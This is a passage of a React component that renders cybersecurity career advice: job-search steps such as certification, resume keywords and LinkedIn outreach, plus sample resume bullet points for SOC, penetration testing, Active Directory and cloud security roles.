                    { step: '3', title: 'Obtain CompTIA Security+ (SY0-701)', desc: 'This fulfills US DoD Directive 8570 baseline requirements and ensures your resume bypasses corporate HR filtering bots.' },
                    { step: '4', title: 'Format Your Resume for ATS', desc: 'Include specific tool keywords: Splunk, Wireshark, Nmap, TCP/IP, Burp Suite, Linux, Active Directory, YARA, EDR.' },
                    { step: '5', title: 'Demonstrate Scripting Automation', desc: 'Add 1 or 2 small Python or Bash security scripts to your GitHub (e.g. an automated port scanner or log analyzer).' },
                    { step: '6', title: 'Leverage LinkedIn Direct Outreach', desc: 'Connect directly with SOC Managers and Senior Pentesters. Share what you learned today rather than sending generic resume blasts.' },
                    { step: '7', title: 'Master the Technical Narrative', desc: 'In interviews, structure technical answers using the STAR method (Situation, Task, Action, Result) with precise security terminology.' }
                  ].map((s) => (
                    <div key={s.step} style={{ display: 'flex', gap: '12px', alignItems: 'flex-start', background: '#060a0f', padding: '10px 14px', borderRadius: '6px', border: '1px solid #162434' }}>
                      <span style={{ width: '22px', height: '22px', borderRadius: '50%', background: 'var(--mint)', color: '#061016', display: 'flex', alignItems: 'center', justifyContent: 'center', fontWeight: 700, fontSize: '11px', flexShrink: 0 }}>
                        {s.step}
                      </span>
                      <div>
                        <strong style={{ color: '#f8fafc', display: 'block', marginBottom: '2px' }}>{s.title}</strong>
                        <span style={{ color: '#94a3b8', lineHeight: '1.5', display: 'block' }}>{s.desc}</span>
                      </div>
                    </div>
                  ))}
                </div>
              </div>

              {/* Right Card: Sample Resume Bullet Points */}
              <div style={{ background: '#0a1017', border: '1px solid #1a2736', borderRadius: '10px', padding: '22px', display: 'flex', flexDirection: 'column', gap: '16px' }}>
                <h3 style={{ margin: 0, fontSize: '18px', color: '#f8fafc', display: 'flex', alignItems: 'center', gap: '8px' }}>
                  <FileText size={18} color="#38bdf8" /> High-Impact Resume Action Bullets
                </h3>
                <p style={{ margin: 0, fontSize: '12px', color: '#94a3b8', lineHeight: '1.6' }}>
                  Replace passive duties ("responsible for checking logs") with metric-driven, action-oriented bullet points:
                </p>

                <div style={{ display: 'flex', flexDirection: 'column', gap: '12px', fontSize: '12px' }}>
                  <div style={{ background: '#060a0f', padding: '12px', borderRadius: '6px', border: '1px solid #162434' }}>
                    <span style={{ fontSize: '10px', color: 'var(--mint)', fontWeight: 700, textTransform: 'uppercase', display: 'block', marginBottom: '4px' }}>
                      ✅ For SOC Analyst Applications:
                    </span>
                    <p style={{ margin: 0, color: '#cbd5e1', lineHeight: '1.5' }}>
                      "Configured simulated Splunk enterprise instance ingesting 15+ log sources; authored custom correlation queries to detect brute-force spikes and reduced mean-time-to-triage by 35%."
                    </p>
                  </div>

                  <div style={{ background: '#060a0f', padding: '12px', borderRadius: '6px', border: '1px solid #162434' }}>
                    <span style={{ fontSize: '10px', color: '#38bdf8', fontWeight: 700, textTransform: 'uppercase', display: 'block', marginBottom: '4px' }}>
                      ✅ For Penetration Testing & AppSec:
                    </span>
                    <p style={{ margin: 0, color: '#cbd5e1', lineHeight: '1.5' }}>
                      "Audited OWASP Top 10 web vulnerabilities across full-stack REST APIs using Burp Suite; uncovered and remediated critical SQL injection and IDOR flaws prior to production deployment."
                    </p>
                  </div>

                  <div style={{ background: '#060a0f', padding: '12px', borderRadius: '6px', border: '1px solid #162434' }}>
                    <span style={{ fontSize: '10px', color: '#f59e0b', fontWeight: 700, textTransform: 'uppercase', display: 'block', marginBottom: '4px' }}>
                      ✅ For Active Directory & Network Hardening:
                    </span>
                    <p style={{ margin: 0, color: '#cbd5e1', lineHeight: '1.5' }}>
                      "Deployed multi-tier Windows Server 2022 Active Directory domain in virtual home lab; audited Kerberos SPN configurations to prevent Kerberoasting attacks and enforced SMBv3 packet signing."
                    </p>
                  </div>

                  <div style={{ background: '#060a0f', padding: '12px', borderRadius: '6px', border: '1px solid #162434' }}>
                    <span style={{ fontSize: '10px', color: '#a78bfa', fontWeight: 700, textTransform: 'uppercase', display: 'block', marginBottom: '4px' }}>
                      ✅ For Cloud Security Engineering:
                    </span>
                    <p style={{ margin: 0, color: '#cbd5e1', lineHeight: '1.5' }}>
                      "Engineered automated Terraform guardrails in AWS enforcing IMDSv2, S3 bucket encryption at rest, and least-privilege IAM trust policies across multi-account AWS Organizations."
                    </p>
                  </div>
                </div>
              </div>
            </div>
          </div>
        )}
      </div>
    </section>
  )
}
